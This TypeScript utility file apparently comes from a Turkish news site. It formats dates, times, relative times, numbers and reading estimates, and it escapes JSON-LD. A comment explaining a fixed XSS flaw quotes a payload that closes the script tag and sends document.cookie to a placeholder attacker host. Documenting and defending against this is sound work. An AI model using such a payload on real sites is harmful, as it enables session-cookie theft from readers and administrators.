import { govdeOku, okunanParcalar } from "./haber-govde";
import { dilEtiketi, type Locale } from "@/i18n/config";

/* ══════════════════════════════════════════════════════════════
   TARİH TERCİHİ (yama 312 · panel › Ayarlar › Genel)

   Saat dilimi, tarih biçimi ve 12/24 saat panelden geliyor.
   Biçim işlevleri yüzlerce yerden argümansız çağrılıyor; ayar
   her çağrıya taşınmak yerine süreç genelinde tutuluyor:
     • sunucu: `getSiteSettings()` ayarı okuyunca kuruyor
       (tarih biçimlenmeden önce her sayfa ayarı zaten okuyor)
     • tarayıcı: `<TarihAyari>` ağacın en üstünde, çizim
       sırasında kuruyor — sunucuyla aynı değer, hidrasyon tutar
   ⚠ "uzun" (varsayılan) bugünkü çıktıyı DEĞİŞTİRMEZ; "nokta" ve
     "iso" sayısal kalıbı her dilde aynı yazar (29.11.2026 /
     2026-11-29).
   ══════════════════════════════════════════════════════════════ */
export type TarihTercihi = { tz: string; bicim: "uzun" | "nokta" | "iso"; saat12: boolean };
const SAAT_DILIMLERI = new Set(["Europe/Istanbul", "Europe/London", "Europe/Berlin"]);
const VARSAYILAN_TERCIH: TarihTercihi = { tz: "Europe/Istanbul", bicim: "uzun", saat12: false };
const ANAHTAR = "__KB_TARIH_TERCIHI";

function tercih(): TarihTercihi {
  return ((globalThis as Record<string, unknown>)[ANAHTAR] as TarihTercihi | undefined) ?? VARSAYILAN_TERCIH;
}

/** Ayardan tercihi kurar; tanınmayan değer varsayılana düşer */
export function tarihTercihiAyarla(a: { saat_dilimi?: unknown; tarih_bicimi?: unknown; saat_bicimi?: unknown } | null | undefined): TarihTercihi {
  const tz = typeof a?.saat_dilimi === "string" && SAAT_DILIMLERI.has(a.saat_dilimi) ? a.saat_dilimi : VARSAYILAN_TERCIH.tz;
  const bicim = a?.tarih_bicimi === "nokta" || a?.tarih_bicimi === "iso" ? a.tarih_bicimi : "uzun";
  const t: TarihTercihi = { tz, bicim, saat12: Number(a?.saat_bicimi) === 12 };
  (globalThis as Record<string, unknown>)[ANAHTAR] = t;
  return t;
}

/** Şu anki tercih (ör. istemciye taşımak için) */
export function tarihTercihi(): TarihTercihi {
  return tercih();
}

function parcalar(d: Date, tz: string) {
  const p = new Intl.DateTimeFormat("en-GB", { day: "2-digit", month: "2-digit", year: "numeric", timeZone: tz })
    .formatToParts(d);
  const al = (t: string) => p.find((x) => x.type === t)?.value ?? "";
  return { g: al("day"), a: al("month"), y: al("year") };
}

function sayisalTarih(d: Date, t: TarihTercihi): string {
  const { g, a, y } = parcalar(d, t.tz);
  return t.bicim === "iso" ? `${y}-${a}-${g}` : `${g}.${a}.${y}`;
}

function saatMetni(d: Date, locale: Locale, t: TarihTercihi): string {
  return new Intl.DateTimeFormat(dilEtiketi(locale), {
    hour: "2-digit", minute: "2-digit", hour12: t.saat12, timeZone: t.tz,
  }).format(d);
}

/** {n} gibi yer tutucuları doldurur */
export function t(
  template: string,
  vars: Record<string, string | number> = {},
): string {
  return template.replace(/\{(\w+)\}/g, (_, k) =>
    k in vars ? String(vars[k]) : `{${k}}`,
  );
}

export function formatDate(iso: string | null | undefined, locale: Locale, withTime = true) {
  /*
   * ⚠ GEÇERSİZ TARİHTE BOŞ DÖNÜYOR.
   * Korumasızken ekrana "Invalid Date" yazıyordu. Çökertmiyor
   * ama okura anlamsız; `relativeTime` ile aynı davranış.
   */
  if (!iso) return "";
  const d = new Date(iso);
  if (!Number.isFinite(d.getTime())) return "";
  const tt = tercih();
  if (tt.bicim !== "uzun") {
    return withTime ? `${sayisalTarih(d, tt)} ${saatMetni(d, locale, tt)}` : sayisalTarih(d, tt);
  }
  return new Intl.DateTimeFormat(dilEtiketi(locale), {
    day: "numeric",
    month: "short",
    year: d.getFullYear() === new Date().getFullYear() ? undefined : "numeric",
    ...(withTime ? { hour: "2-digit", minute: "2-digit", hour12: tt.saat12 } : {}),
    timeZone: tt.tz,
  }).format(d);
}

/**
 * "Ekim 2026" — ay ve yıl.
 *
 * ┌─ NEDEN BURADA, BİLEŞENİN İÇİNDE DEĞİL ⚠️ ──────────────────┐
 * │ Profil kartında doğrudan                                    │
 * │   new Date(x).toLocaleDateString("tr-TR", {...})           │
 * │ çağrılıyordu. SAAT DİLİMİ VERİLMEYİNCE sunucu kendi         │
 * │ dilimini, tarayıcı okurun dilimini kullanıyor: ayın ilk ya  │
 * │ da son günü iki taraf FARKLI AY yazıyor ve React hydration  │
 * │ uyumsuzluğu (#418) veriyor.                                  │
 * │                                                               │
 * │ Bu dosyadaki diğer biçimlendiriciler zaten                   │
 * │ `timeZone: "Europe/Istanbul"` ile sabitlenmiş; bu da aynı    │
 * │ kurala giriyor.                                               │
 * └───────────────────────────────────────────────────────────────┘
 */
export function ayYil(iso: string | null | undefined, locale: Locale): string {
  if (!iso) return "";
  const d = new Date(iso);
  if (!Number.isFinite(d.getTime())) return "";
  return new Intl.DateTimeFormat(dilEtiketi(locale), {
    month: "long",
    year: "numeric",
    timeZone: tercih().tz,
  }).format(d);
}

/**
 * Tam sayısal tarih: 20.05.2026
 *
 * Göreli zaman ("3 saat önce") okunur ama belirsizdir; arşiv
 * haberlerinde okur kesin tarihi arar. İkisi birlikte gösteriliyor.
 */
export function fullDate(iso: string, locale: Locale) {
  const tt = tercih();
  const d = new Date(iso);
  if (tt.bicim !== "uzun") return sayisalTarih(d, tt);
  return new Intl.DateTimeFormat(dilEtiketi(locale), {
    day: "2-digit",
    month: "2-digit",
    year: "numeric",
    timeZone: tt.tz,
  }).format(d);
}

export function formatTime(iso: string, locale: Locale) {
  return saatMetni(new Date(iso), locale, tercih());
}

/** "3 dk önce" — listelerde tarihten daha okunur */
/**
 * "3 dakika önce", "2 gün önce", "1 hafta önce"…
 *
 * ┌─ `numeric: "auto"` KULLANILMIYOR ⚠️ ──────────────────────┐
 * │ Tarayıcının kendi çevirisi Türkçede tuhaf sonuçlar         │
 * │ veriyordu: 0 dakika için "bu dakika", 1 gün için "dün".    │
 * │ Haber sitesinde "bu dakika" diye bir zaman ifadesi yok.    │
 * │                                                              │
 * │ `numeric: "always"` her zaman sayı veriyor ("0 dakika       │
 * │ önce"), o da doğal değil. Bu yüzden eşikler elle            │
 * │ yazılıyor.                                                   │
 * └──────────────────────────────────────────────────────────────┘
 *
 * ⚠ Bir haftadan eskisi göreli değil, TARİH gösteriyor:
 * "37 hafta önce" kimseye bir şey ifade etmiyor.
 */
export function relativeTime(iso: string | null | undefined, locale: Locale, simdi?: number): string {
  /*
   * ┌─ GEÇERSİZ TARİH SAYFAYI ÇÖKERTİYORDU ⚠️ ──────────────────┐
   * │ `published_at` boş ya da bozuksa `new Date(...)` NaN       │
   * │ üretiyor. NaN hiçbir karşılaştırmaya takılmıyor            │
   * │ (`NaN < 0` da `NaN < 45` de false), akış en sona kadar     │
   * │ iniyor ve `Intl.RelativeTimeFormat.format(NaN)` çağrılıyor.│
   * │                                                              │
   * │ O metot sonlu olmayan değerde RangeError FIRLATIYOR. Bu    │
   * │ bir istemci bileşeninde olduğu için tüm sayfa çöküyordu:   │
   * │   "Application error: a client-side exception has occurred"│
   * │                                                              │
   * │ Yazar sayfasında haberlerin tarihi dolu olduğu için sorun  │
   * │ görünmüyordu; kaynak (IHA) haberlerinde tarih boş          │
   * │ olabildiğinden yalnızca yayıncı sayfası patlıyordu.        │
   * └──────────────────────────────────────────────────────────────┘
   */
  if (!iso) return "";

  const zaman = new Date(iso).getTime();
  if (!Number.isFinite(zaman)) return "";

  /* 43: istemci bileşenleri sayfanın "şimdi"sini veriyor (ZamanSaglayici) — hidrasyonda sunucuyla aynı metin */
  const diff = (simdi ?? Date.now()) - zaman;
  const sn = Math.round(diff / 1000);

  /* Gelecek tarih (zamanlanmış haber) — göreli anlamsız */
  if (sn < 0) return formatDate(iso, locale, false);

  const rtf = new Intl.RelativeTimeFormat(dilEtiketi(locale), {
    numeric: "always",
  });

  if (sn < 45) {
    /* "0 saniye önce" yerine düz bir ifade: dilin kendi "şimdi"si
       (yama 314 — sabit dört dil yerine Intl: tr "şimdi", fr "maintenant", fa "اکنون") */
    return new Intl.RelativeTimeFormat(dilEtiketi(locale), { numeric: "auto" }).format(0, "second");
  }
  if (sn < 3600) return rtf.format(-Math.round(sn / 60), "minute");

  const saat = Math.round(sn / 3600);
  if (saat < 24) return rtf.format(-saat, "hour");

  const gun = Math.round(sn / 86400);
  if (gun < 7) return rtf.format(-gun, "day");

  const hafta = Math.round(gun / 7);
  if (hafta < 5) return rtf.format(-hafta, "week");

  /* Bir aydan eskisi tarih olarak — göreli ifade anlamsızlaşıyor */
  return formatDate(iso, locale, false);
}

/**
 * "2 Eylül 2026 11:55"
 *
 * Künyede iki ayrı tarih gösteriliyordu (biri `02.09.2026`,
 * diğeri `2 Eyl 11:56`); aynı bilgi iki kez ve iki farklı
 * biçimde. Tek satır, okunaklı biçim.
 */
export function tamTarih(iso: string, locale: Locale): string {
  const tt = tercih();
  const d = new Date(iso);
  if (tt.bicim !== "uzun") return `${sayisalTarih(d, tt)} ${saatMetni(d, locale, tt)}`;
  return new Intl.DateTimeFormat(dilEtiketi(locale), {
    day: "numeric", month: "long", year: "numeric",
    hour: "2-digit", minute: "2-digit", hour12: tt.saat12, timeZone: tt.tz,
  }).format(d);
}

export function formatNumber(n: number, locale: Locale, digits = 2) {
  return new Intl.NumberFormat(dilEtiketi(locale), {
    minimumFractionDigits: digits,
    maximumFractionDigits: digits,
  }).format(n);
}

export function compactNumber(n: number, locale: Locale) {
  return new Intl.NumberFormat(dilEtiketi(locale), {
    notation: "compact",
    maximumFractionDigits: 1,
  }).format(n);
}

/**
 * Okuma süresi (metinden).
 * Türkçe için dakikada ~200 kelime; en az 1 dakika.
 */
export function readingMinutes(text: string | null | undefined): number {
  if (!text) return 1;
  const words = text.trim().split(/\s+/).length;
  return Math.max(1, Math.round(words / 200));
}

/**
 * Bir haberin okuma süresi.
 *
 * ÖNCE veritabanındaki `reading_minutes` kolonu okunur — o değer
 * haberin TAM GÖVDESİNDEN hesaplanır. Liste kartları gövdeyi
 * indirmediği için buradan hesaplamaya çalışmak her habere
 * "1 dakika" yazdırıyordu; hatanın sebebi buydu.
 */
export function articleMinutes(a: {
  reading_minutes?: number | null;
  summary?: string | null;
  body?: unknown;
}): number {
  if (a.reading_minutes && a.reading_minutes > 0) return a.reading_minutes;
  const text = plainText(a.body, a.summary ?? null);
  return readingMinutes(text || a.summary);
}

export function plainText(
  body: unknown,
  fallback: string | null = null,
): string {
  if (typeof body === "string") return body;
  /*
   * 58: bloklar `govdeOku` ile okunur; okunan parçalar sayfadaki `data-tts-blok` öğeleriyle AYNI sırada (liste
   *   maddeleri ayrı ayrı; görsel, haber kartı ve ayırıcı okunmaz). Sesli anlatımın kelime vurgusu bu hizaya bağlı.
   */
  if (Array.isArray(body)) {
    return govdeOku(body).flatMap(okunanParcalar).join(" ");
  }
  /*
   * ⚠ TEK NESNE BİÇİMİ DE VAR.
   * Bot bazı haberlerin gövdesini `{"text": "..."}` olarak
   * yazıyor (ölçüldü: test veritabanında 59 satır). Burada
   * `fallback`e düşülünce haberin açıklaması ve arama metni
   * ÖZETTEN türetiliyordu, gövdeden değil.
   */
  if (body && typeof body === "object" && "text" in body) {
    const t = (body as { text?: unknown }).text;
    if (typeof t === "string" && t.trim()) return t;
  }
  return fallback ?? "";
}

/**
 * JSON-LD'yi `<script>` etiketinin içine güvenle gömer.
 *
 * ┌─ SAKLI XSS ⚠️ ─────────────────────────────────────────────┐
 * │ `JSON.stringify` tırnakları kaçırıyor ama `<` ve `/`       │
 * │ karakterlerine dokunmuyor. Haber başlığı şunu içerirse:    │
 * │                                                              │
 * │   </script><script>fetch('//saldirgan/'+document.cookie)   │
 * │                                                              │
 * │ tarayıcı script etiketini ERKEN KAPATIYOR ve saldırganın   │
 * │ kodunu çalıştırıyor. Başlığı yazarlar giriyor — yani bir   │
 * │ yazar hesabı, siteyi gezen HERKESTE (yöneticiler dahil)    │
 * │ kod çalıştırabilir ve oturum çerezlerini çalabilirdi.      │
 * │                                                              │
 * │ Çözüm: tehlikeli karakterler Unicode kaçışına çevriliyor.  │
 * │ JSON olarak anlamı aynı kalıyor — `JSON.parse` ikisini de  │
 * │ aynı okuyor — ama HTML çözümleyici artık etiket sonu       │
 * │ görmüyor.                                                    │
 * └──────────────────────────────────────────────────────────────┘
 */
export function guvenliJsonLd(veri: unknown): string {
  return JSON.stringify(veri)
    .replace(/</g, "\\u003c")
    .replace(/>/g, "\\u003e")
    .replace(/&/g, "\\u0026")
    /* U+2028/2029 bazı çözümleyicilerde satır sonu sayılıyor */
    .replace(/\u2028/g, "\\u2028")
    .replace(/\u2029/g, "\\u2029");
}
